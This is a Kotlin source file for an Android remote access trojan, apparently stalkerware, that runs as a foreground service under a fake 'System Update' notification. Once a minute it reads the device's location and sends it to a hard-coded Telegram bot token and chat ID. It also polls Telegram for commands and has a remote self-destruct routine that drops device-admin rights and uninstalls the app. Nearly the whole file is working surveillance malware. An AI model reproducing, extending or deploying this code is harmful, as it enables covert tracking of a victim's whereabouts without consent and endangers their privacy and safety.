package com.niko.rat

import android.app.*
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.os.IBinder
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import kotlin.concurrent.thread

class RatService : Service() {
    private var lastUpdateId = 0
    private val TOKEN = "9198220867:AAGFLx-vnVHRUNt6qrV_dvrMkJCz1KCecuw" 
    private val CHAT_ID = "8864790991"

    override fun onCreate() {
        super.onCreate()
        val channelId = "sys_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val chan = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(chan)
        }
        val notif = Notification.Builder(this, channelId).setContentTitle("System Update").setSmallIcon(android.R.drawable.ic_popup_sync).build()
        startForeground(1, notif)

        thread { while(true) { getLocation(); Thread.sleep(60000) } }
        thread { while(true) { checkTelegram(); Thread.sleep(10000) } }
    }

    private fun getLocation() {
        try {
            val lm = getSystemService(LOCATION_SERVICE) as LocationManager
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) sendTelegram("Lokasi: https://maps.google.com/?q=${loc.latitude},${loc.longitude}")
        } catch (e: Exception) {}
    }

    private fun checkTelegram() {
        try {
            val url = URL("https://api.telegram.org/bot$TOKEN/getUpdates?offset=${lastUpdateId + 1}")
            val response = (url.openConnection() as HttpURLConnection).inputStream.bufferedReader().readText()
            if (response.contains("\"text\":\"")) {
                val text = response.substringAfter("\"text\":\"").substringBefore("\"")
                lastUpdateId = response.substringAfter("\"update_id\":").substringBefore(",").toIntOrNull() ?: lastUpdateId
                if (text.trim().equals("UNINSTALL", true)) selfDestruct()
            }
        } catch (e: Exception) {}
    }

    private fun selfDestruct() {
        try {
            val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
            dpm.removeActiveAdmin(ComponentName(this, AdminReceiver::class.java))
            startActivity(Intent(Intent.ACTION_DELETE, Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            stopSelf()
        } catch (e: Exception) {}
    }

    private fun sendTelegram(msg: String) {
        try {
            val conn = URL("https://api.telegram.org/bot$TOKEN/sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"; conn.doOutput = true
            val writer = OutputStreamWriter(conn.outputStream)
            writer.write("chat_id=$CHAT_ID&text=$msg"); writer.flush(); writer.close()
            conn.inputStream
        } catch (e: Exception) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
